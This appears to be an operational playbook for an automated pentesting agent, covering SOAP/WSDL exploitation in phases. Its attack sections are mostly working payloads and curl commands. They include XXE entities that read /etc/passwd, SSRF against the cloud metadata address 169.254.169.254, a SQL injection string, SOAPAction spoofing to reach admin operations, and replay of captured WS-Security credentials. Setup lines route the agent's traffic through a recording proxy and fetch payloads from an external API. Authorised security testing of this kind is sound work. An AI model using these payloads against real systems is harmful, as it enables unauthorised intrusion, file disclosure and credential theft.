# SOAP/WSDL Exploitation

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=soap-injection&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

SOAP (Simple Object Access Protocol) web services expose XML-based endpoints often with
WSDL (Web Services Description Language) files that document every operation, parameter,
and type. These are common in enterprise/.NET/Java environments and frequently have weaker
security controls than modern REST APIs.

## When to Use

- WSDL files discoverable at `?wsdl` or `?WSDL` endpoints
- Application uses `.asmx`, `.svc`, `.jws`, or `/ws/` paths
- XML/SOAP envelope detected in traffic
- Enterprise/legacy application with Java/.NET backend

## Phase 1 — Discovery

```bash
# WSDL endpoint discovery
for ext in "?wsdl" "?WSDL" "?wsdl=1" "/wsdl" "?xsd" "?xsd=1"; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET/service$ext")
  echo "$ext → $CODE"
done

# Common SOAP endpoint paths
for path in "/ws/" "/soap/" "/services/" "/axis/" "/axis2/" "/.asmx" "/.svc" "/.jws"; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET$path")
  echo "$path → $CODE"
done

# Parse WSDL for operations
curl -s "$TARGET/service?wsdl" | grep -oP '<wsdl:operation name="\K[^"]*'
```

## Phase 2 — WSDL Analysis

```bash
# Download and analyze WSDL
curl -s "$TARGET/service?wsdl" -o service.wsdl

# Extract operations (methods)
grep -oP 'operation name="\K[^"]*' service.wsdl | sort -u

# Extract types/parameters
grep -oP 'element name="\K[^"]*' service.wsdl | sort -u

# Find data types
grep -oP 'type="\K[^"]*' service.wsdl | sort -u

# Check for WS-Security headers
grep -i "security\|wsse\|UsernameToken" service.wsdl
```

## Phase 3 — SOAP Injection Attacks

### XML Injection in SOAP Parameters
```xml
POST /service HTTP/1.1
Content-Type: text/xml; charset=utf-8
SOAPAction: "GetUser"

<?xml version="1.0" encoding="UTF-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetUser>
      <userId>1</userId>
    </GetUser>
  </soap:Body>
</soap:Envelope>
```

### XXE via SOAP
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetUser>
      <userId>&xxe;</userId>
    </GetUser>
  </soap:Body>
</soap:Envelope>
```

### SQLi via SOAP Parameters
```xml
<GetUser>
  <userId>1' OR '1'='1</userId>
</GetUser>
```

### SSRF via SOAP
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <Process>
      <url>&xxe;</url>
    </Process>
  </soap:Body>
</soap:Envelope>
```

### SOAPAction Header Manipulation
```bash
# Access unauthorized operations by changing SOAPAction
curl -s -X POST "$TARGET/service" \
  -H "Content-Type: text/xml" \
  -H 'SOAPAction: "AdminGetAllUsers"' \
  -d '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><AdminGetAllUsers/></soap:Body></soap:Envelope>'
```

### ThreadLocal Auth Bypass (JAX-WS)
```bash
# In JAX-WS services, authentication context may be stored in ThreadLocal
# Race condition: send unauthenticated request immediately after authenticated one
# The thread may still have the previous user's auth context
# Chain with hunt-race-condition for execution
```

## Phase 4 — WS-Security Token Attacks

```xml
<!-- Replay captured WS-Security token -->
<soap:Header>
  <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
    <wsse:UsernameToken>
      <wsse:Username>admin</wsse:Username>
      <wsse:Password Type="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText">CAPTURED_PASSWORD</wsse:Password>
    </wsse:UsernameToken>
  </wsse:Security>
</soap:Header>

<!-- Try without security header entirely -->
<!-- Some services don't enforce WS-Security on all operations -->
```

## Phase 5 — Validation

```bash
# Test through recording proxy
curl -s -X POST "$TARGET/service" \
  -H "Content-Type: text/xml" \
  -H 'SOAPAction: "GetUser"' \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -d '<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><GetUser><userId>1</userId></GetUser></soap:Body></soap:Envelope>'
```

## Severity Classification

| Finding | Severity |
|---|---|
| XXE via SOAP → file read / SSRF | Critical |
| SQLi via SOAP parameter | Critical |
| SOAPAction manipulation → unauthorized admin operations | High–Critical |
| WS-Security bypass → unauthenticated access | High |
| WSDL disclosure revealing internal operations | Medium |
| ThreadLocal auth bypass (JAX-WS race) | High |

## References

- HackTricks: .NET SOAP WSDL Client Exploitation, SOAP JAX-WS ThreadLocal Auth Bypass
- OWASP: Web Service Security Testing
- WS-Attacks.org catalog

## Handoff

After confirming SOAP vulnerability:
- XXE found → chain with `xxe` for full exploitation
- SQLi found → chain with `sql-injection`
- Auth bypass → chain with `authentication-flow-bypass`
- Run `triage-validation` on the finding
